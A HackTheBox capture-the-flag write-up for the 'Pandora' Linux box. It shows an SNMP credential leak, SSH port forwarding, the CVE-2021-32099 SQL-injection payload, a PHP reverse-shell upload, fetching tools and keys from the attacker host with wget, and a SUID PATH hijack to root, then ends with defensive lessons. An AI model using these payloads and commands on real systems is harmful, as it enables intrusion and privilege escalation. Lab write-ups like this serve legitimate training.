# 📦 Pandora — HackTheBox Writeup

> **Platform:** HackTheBox
> **Difficulty:** Medium
> **OS:** Linux (Ubuntu 20.04)
> **Author:** [Tanvir Ahmed](https://github.com/Tanvir-2) | [Portfolio](https://tanvirkarim.it)
> **Status:** ✅ Completed
> **Tags:** `SNMP` `snmpwalk` `Credential Leak` `SSH` `Port Forwarding` `Pandora FMS` `CVE-2021-32099` `SQLi` `File Upload` `SUID PATH Hijack` `Privilege Escalation`

---

## 📋 Table of Contents

1. [Lab Overview](#lab-overview)
2. [Reconnaissance](#reconnaissance)
3. [SNMP Enumeration — Credential Leak](#snmp-enumeration--credential-leak)
4. [Initial Access](#initial-access)
5. [Horizontal Escalation — Pandora FMS (Port Forward + SQLi)](#horizontal-escalation--pandora-fms-port-forward--sqli)
6. [Web Shell Upload → matt](#web-shell-upload--matt)
7. [Privilege Escalation — SUID PATH Hijack](#privilege-escalation--suid-path-hijack)
8. [Flags](#flags)
9. [Attack Chain](#-attack-chain)
10. [Skills Demonstrated](#-skills-demonstrated)
11. [Lessons Learned](#-lessons-learned)
12. [References](#references)
13. [Tools Used](#tools-used)

---

## 🏛️ Lab Overview

| Field | Details |
|-------|---------|
| **Target IP** | `10.129.156.225` |
| **Hostname** | `pandora` (vhost `pandora.panda.htb`) |
| **OS** | Ubuntu 20.04.3 LTS |
| **Difficulty** | Medium |
| **Focus Areas** | SNMP enumeration, SSH port forwarding, Pandora FMS SQLi, file-upload RCE, SUID PATH hijack |

**Lab Summary:**
Pandora begins with a **UDP SNMP** service leaking a process command line containing cleartext credentials (`daniel:HotelBabylon23`), granting SSH access. An internal-only virtual host runs **Pandora FMS** as the user **matt**; reaching it via SSH **port forwarding** exposes a SQL-injection authentication bypass (**CVE-2021-32099**) that grants admin, followed by a **file-upload** web shell for a shell as matt. Finally, a **SUID binary** (`pandora_backup`) calling `tar` without an absolute path is hijacked via **PATH** manipulation to reach **root**.

---

## 🔍 Reconnaissance

### TCP Port Scan

```bash
nmap -sV -sC -sS -A -T5 -p- -Pn 10.129.156.225
```

<img width="988" height="542" alt="image" src="https://github.com/user-attachments/assets/217f585e-5b8f-4932-b334-5d0861475737" />



| Port | Service | Version/Details |
|------|---------|-----------------|
| 22/tcp | ssh | OpenSSH 8.2p1 Ubuntu |
| 80/tcp | http | Apache httpd 2.4.41 — "Play \| Landing" (extension of Panda.HTB) |

### UDP Scan

The TCP surface is thin, so a UDP scan is run — revealing SNMP:

```bash
nmap -sU -p 161 -T5 10.129.156.225
```

<img width="605" height="203" alt="image" src="https://github.com/user-attachments/assets/60eecec5-f8a1-4238-8605-b4887281b967" />


```
161/udp open snmp
```

> **🎯 Finding:** SNMP (161/udp) is frequently overlooked. With the default community string `public`, it can leak process lists, users, and even credentials passed on command lines.

---

## 💥 SNMP Enumeration — Credential Leak

Confirm the community string and version, then walk the MIB:

```bash
snmp-check 10.129.156.225
# -> SNMPv1, community 'public'

snmpwalk -c public -v1 10.129.156.225
```

<img width="827" height="161" alt="image" src="https://github.com/user-attachments/assets/e2e1bf46-2d16-4144-9afd-4f21febf6871" />


The process table leaks a command line containing cleartext credentials:

```
/bin/bash -c '/usr/bin/host_check -u daniel -p HotelBabylon23'
```

**Credentials recovered:**

```
daniel : HotelBabylon23
```

> **🎯 Finding:** Credentials passed as command-line arguments are visible to SNMP (and any local user via `ps`). This is a classic SNMP information-disclosure win.

---

## 🚪 Initial Access

Authenticate over SSH as daniel:

```bash
ssh daniel@10.129.156.225
# password: HotelBabylon23
```

<img width="968" height="801" alt="image" src="https://github.com/user-attachments/assets/e0eee660-4df6-4f37-bddc-b8c0d442f7c0" />


```
Welcome to Ubuntu 20.04.3 LTS
daniel@pandora:~$
```

daniel can see `/home/matt/user.txt` but **cannot read it** — a horizontal escalation to **matt** is required.

<img width="952" height="263" alt="image" src="https://github.com/user-attachments/assets/0a2b3976-96b4-4aec-b2d1-d494ea5c6de3" />


---

## 🔁 Horizontal Escalation — Pandora FMS (Port Forward + SQLi)

Running **linpeas** highlights an Apache virtual host that is not reachable externally:

```bash
# target
cd /tmp
wget http://10.10.16.38:8000/linpeas.sh
chmod 777 linpeas.sh
./linpeas.sh
```

<img width="701" height="337" alt="image" src="https://github.com/user-attachments/assets/59876aeb-0b1b-4696-a6de-1b375b4107e9" />
<img width="840" height="252" alt="image" src="https://github.com/user-attachments/assets/2fdc551d-9ec5-4645-bdca-322f176daf49" />
<img width="432" height="64" alt="image" src="https://github.com/user-attachments/assets/4f162e31-dea9-421d-9dfa-58cbf4e1bbe7" />


The vhost configuration reveals an internal site running **as matt**:

```apache
<VirtualHost localhost:80>
    ServerName pandora.panda.htb
    DocumentRoot /var/www/pandora
    AssignUserID matt matt
    ...
</VirtualHost>
```

<img width="938" height="338" alt="image" src="https://github.com/user-attachments/assets/73ed33a9-a4ef-43bb-acfe-c74baf52767d" />


### Port Forward to the Internal vhost

The Pandora FMS console is bound to localhost only — tunnel it out over SSH:

```bash
ssh -L 8084:localhost:80 -N -f -l daniel 10.129.156.225
# then browse to:
http://localhost:8084/pandora_console/
```

<img width="606" height="99" alt="image" src="https://github.com/user-attachments/assets/d9856a7a-28e1-4535-94a0-59f33902d4fa" />


The console identifies itself as **Pandora FMS v7.0NG.742_FIX_PERL2020** — vulnerable to **CVE-2021-32099**, an unauthenticated SQL-injection authentication bypass in `chart_generator.php`.

### SQLi Authentication Bypass (CVE-2021-32099)

```
http://localhost:8084/pandora_console/include/chart_generator.php?session_id=a' UNION SELECT 'a',1,'id_usuario|s:5:"admin";' as data FROM tsessions_php WHERE '1'='1
```

<img width="1665" height="741" alt="image" src="https://github.com/user-attachments/assets/67dfbd6f-eced-4f50-a710-d52d87365106" />


Browsing back to `/pandora_console/` now loads an authenticated **admin** session.

> **🎯 Finding:** The injection forges a PHP session associating the browser with the `admin` user — full console access without credentials.

---

## 🐚 Web Shell Upload → matt

As Pandora admin, the **File manager** (Admin tools → Extension manager → File manager) allows uploading a PHP web shell into the web root:

```bash
# attacker: prepare the shell
cp /usr/share/webshells/php/php-reverse-shell.php shell.php
# (set $ip / $port to the attacker)
```

Upload `shell.php` via the File manager, then trigger it (the console runs as **matt**):

```
http://localhost:8084/pandora_console/images/shell.php
```

<img width="824" height="671" alt="image" src="https://github.com/user-attachments/assets/769df2a5-8175-4aa5-b34f-3b24cd389840" />
<img width="826" height="404" alt="image" src="https://github.com/user-attachments/assets/d1791594-b8d9-4001-ba3e-75e6f52ab40d" />
<img width="861" height="301" alt="image" src="https://github.com/user-attachments/assets/31d61126-e21a-4654-abbd-5bdb04e9fd74" />



A reverse shell returns as **matt**. Stabilise it:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

### User Flag

```bash
cat /home/matt/user.txt
```

<img width="482" height="355" alt="image" src="https://github.com/user-attachments/assets/e9169ff8-5d68-4c17-a009-58d415b45cb3" />


```
4a510fe2b654be05a847d841e175e4b1
```

For a stable session, drop an SSH key for matt:

```bash
# as matt
mkdir -p ~/.ssh
wget http://10.10.16.38:8000/pandora.pub -O ~/.ssh/authorized_keys
chmod -R 700 ~/.ssh
# attacker
ssh -i pandora matt@10.129.156.225
```
<img width="644" height="401" alt="image" src="https://github.com/user-attachments/assets/a36ff9d7-da3e-4c03-9e16-a5d26fb25605" />
<img width="647" height="345" alt="image" src="https://github.com/user-attachments/assets/8cc7331f-91c4-4416-b41a-a59001c02f54" />
<img width="611" height="218" alt="image" src="https://github.com/user-attachments/assets/ac820848-eacf-4b9e-b6b2-e6863ef07fd3" />
<img width="975" height="776" alt="image" src="https://github.com/user-attachments/assets/453d1608-07d2-425b-a690-87b93940fb6d" />


---

## 🔺 Privilege Escalation — SUID PATH Hijack

As matt, a custom **SUID** binary `/usr/bin/pandora_backup` is present. It invokes `tar` **without an absolute path**, so it resolves `tar` from `$PATH` — a classic PATH-hijack vector.

```bash
ls -l /usr/bin/pandora_backup    # -rwsr-xr-x (SUID root)
```

### Hijack `tar` via PATH

Create a malicious `tar` that spawns a shell, prepend the current directory to `PATH`, and run the SUID binary:

```bash
cd /tmp
echo "/bin/bash" > tar
chmod 777 tar
export PATH=.:$PATH
/usr/bin/pandora_backup
```

<img width="371" height="97" alt="image" src="https://github.com/user-attachments/assets/e1f02866-3c50-4248-805f-7257a75e1348" />


Because `pandora_backup` runs as root and calls the hijacked `tar`, a **root shell** is spawned:

```
PandoraFMS Backup Utility
Now attempting to backup PandoraFMS client
root@pandora:/tmp# id
uid=0(root) gid=0(root) groups=0(root)
```

> **🏆 Root achieved** via SUID PATH hijacking.

---

## 🚩 Flags

```bash
cd /root
cat root.txt
```

<img width="438" height="184" alt="image" src="https://github.com/user-attachments/assets/6f7217bc-fd24-4555-8a3a-710509a12f93" />


| Flag | Location | Value |
|------|----------|-------|
| **user.txt** | `/home/matt/user.txt` | `4a510fe2b654be05a847d841e175e4b1` |
| **root.txt** | `/root/root.txt` | `2942bb6769d10d941a7ae670f719dc8d` |

---

## 🗺️ Attack Chain

```
┌─────────────────────────────────────────────────────────────────────────┐
│                       PANDORA — ATTACK CHAIN                           │
└─────────────────────────────────────────────────────────────────────────┘

[Attacker 10.10.16.38]
        │
        │ 1. Nmap TCP → 22 (SSH), 80 (Apache "Play")
        │ 2. Nmap UDP → 161 (SNMP)  ⭐
        ▼
[SNMP Enumeration]
        │
        │ 3. snmp-check / snmpwalk -c public -v1
        │ 4. process cmdline leaks daniel : HotelBabylon23
        ▼
[Initial Access — daniel]
        │
        │ 5. ssh daniel@target
        │ 6. /home/matt/user.txt not readable
        ▼
[Horizontal Esc — Pandora FMS]
        │
        │ 7. linpeas → internal vhost pandora.panda.htb (AssignUserID matt)
        │ 8. ssh -L 8084:localhost:80 → reach console
        │ 9. Pandora FMS 7.0NG.742 → CVE-2021-32099 SQLi auth bypass
        │        chart_generator.php?session_id=...UNION SELECT...admin
        ▼
[Web Shell Upload — matt]
        │
        │ 10. File manager → upload shell.php → images/shell.php
        │ 11. trigger → reverse shell as matt
        │ 12. user.txt → 4a510fe2b654be05a847d841e175e4b1
        │ 13. drop SSH key for stable matt access
        ▼
[Privesc — SUID PATH hijack]
        │
        │ 14. /usr/bin/pandora_backup (SUID) calls tar w/o abs path  ⭐
        │ 15. echo /bin/bash > /tmp/tar ; chmod 777 ; export PATH=.:$PATH
        │ 16. /usr/bin/pandora_backup → root shell
        ▼
[Root]
        │
        │ 17. root.txt → 2942bb6769d10d941a7ae670f719dc8d
        ▼
[🏆 PWNED]
```

---

## 🛡️ Skills Demonstrated

| # | Skill | MITRE ATT&CK Technique | TTP ID |
|---|-------|------------------------|--------|
| 1 | TCP & UDP port scanning | Network Service Discovery | T1046 |
| 2 | SNMP enumeration (snmpwalk) | Network Service Discovery | T1046 |
| 3 | Credential harvesting from process args | Unsecured Credentials | T1552 |
| 4 | SSH access with leaked creds | Valid Accounts | T1078 |
| 5 | Local enumeration (linpeas) | System Information Discovery | T1082 |
| 6 | SSH local port forwarding | Protocol Tunneling | T1572 |
| 7 | SQL injection auth bypass (CVE-2021-32099) | Exploit Public-Facing Application | T1190 |
| 8 | Web shell upload | Server Software Component: Web Shell | T1505.003 |
| 9 | Reverse shell as matt | Command and Scripting Interpreter: Unix Shell | T1059.004 |
| 10 | SSH authorized_keys persistence | Account Manipulation: SSH Authorized Keys | T1098.004 |
| 11 | SUID PATH hijack → root | Hijack Execution Flow: Path Interception | T1574.007 |

---

## 📚 Lessons Learned

### 🔴 Offensive Perspective

1. **Always scan UDP.** The entire box hinged on SNMP (161/udp), invisible to a TCP-only scan. A quick UDP sweep of common ports is non-negotiable.

2. **SNMP leaks credentials.** `snmpwalk` with `public` exposed a process running with `-u daniel -p HotelBabylon23` on its command line. Process arguments are a goldmine.

3. **Look for internal-only vhosts.** linpeas surfaced `pandora.panda.htb` bound to localhost and running as matt. SSH port forwarding turns an internal service into a reachable target.

4. **Fingerprint the app → find the CVE.** Pandora FMS 7.0NG.742 maps to CVE-2021-32099, a trivial SQLi auth bypass that forges an admin session.

5. **SUID binaries that call tools by name are PATH-hijackable.** `pandora_backup` invoked `tar` without an absolute path — placing a malicious `tar` in `$PATH` and running the SUID binary yields root. Always inspect custom SUID binaries with `strings`/`ltrace`.

### 🔵 Defensive Perspective

1. **Lock down SNMP.** Change default community strings, prefer SNMPv3 with authentication/encryption, and never pass secrets on command lines where SNMP or `ps` can read them.

2. **Don't embed credentials in process arguments.** Use environment files or secret managers; command-line args are world-readable.

3. **Patch Pandora FMS (CVE-2021-32099).** Update to a fixed release and restrict the console to trusted networks; validate and parameterize all SQL inputs.

4. **Harden file-upload and admin modules.** Enforce upload allow-lists, store uploads outside the web root, and disable script execution there.

5. **Write SUID binaries defensively.** Always call external tools by absolute path, sanitize `PATH`, and drop privileges before invoking helpers. Audit the filesystem for unnecessary SUID binaries.

### 🟡 Key Takeaways

- **UDP scanning wins boxes** — SNMP was the only way in.
- **Process arguments leak secrets** — SNMP turned a cmdline into credentials.
- **Tunnels expose internal apps** — port forwarding reached the Pandora console.
- **Custom SUID binaries are prime privesc** — a missing absolute path = instant root.

---

## 📎 References

| Resource | URL |
|----------|-----|
| CVE-2021-32099 — Pandora FMS SQLi | https://nvd.nist.gov/vuln/detail/CVE-2021-32099 |
| GTFOBins — tar / PATH hijack | https://gtfobins.github.io/ |
| SNMP enumeration (snmpwalk) | https://book.hacktricks.xyz/network-services-pentesting/pentesting-snmp |
| MITRE ATT&CK — Path Interception | https://attack.mitre.org/techniques/T1574/007/ |
| MITRE ATT&CK — Protocol Tunneling | https://attack.mitre.org/techniques/T1572/ |
| HackTheBox — Pandora | https://www.hackthebox.com/ |

---

## 🧰 Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | TCP and UDP port scanning |
| `snmp-check` / `snmpwalk` | SNMP enumeration and credential leak |
| `ssh` | Foothold as daniel; local port forwarding; matt key access |
| `linpeas` | Local privilege-escalation enumeration |
| Browser / `curl` | Pandora FMS SQLi auth bypass (CVE-2021-32099) |
| Pandora FMS File manager | Uploading the PHP web shell |
| `nc` / `python3 pty` | Reverse shell and TTY stabilisation |
| Malicious `tar` + `PATH` | SUID `pandora_backup` hijack → root |

---

<div align="center">

**[⬅ Back to Portfolio](https://github.com/Tanvir-2) | [🌐 tanvirkarim.it](https://tanvirkarim.it)**

*Pandora — HackTheBox | Medium | SNMP Leak → SQLi → File Upload → SUID PATH Hijack → Root*

</div>
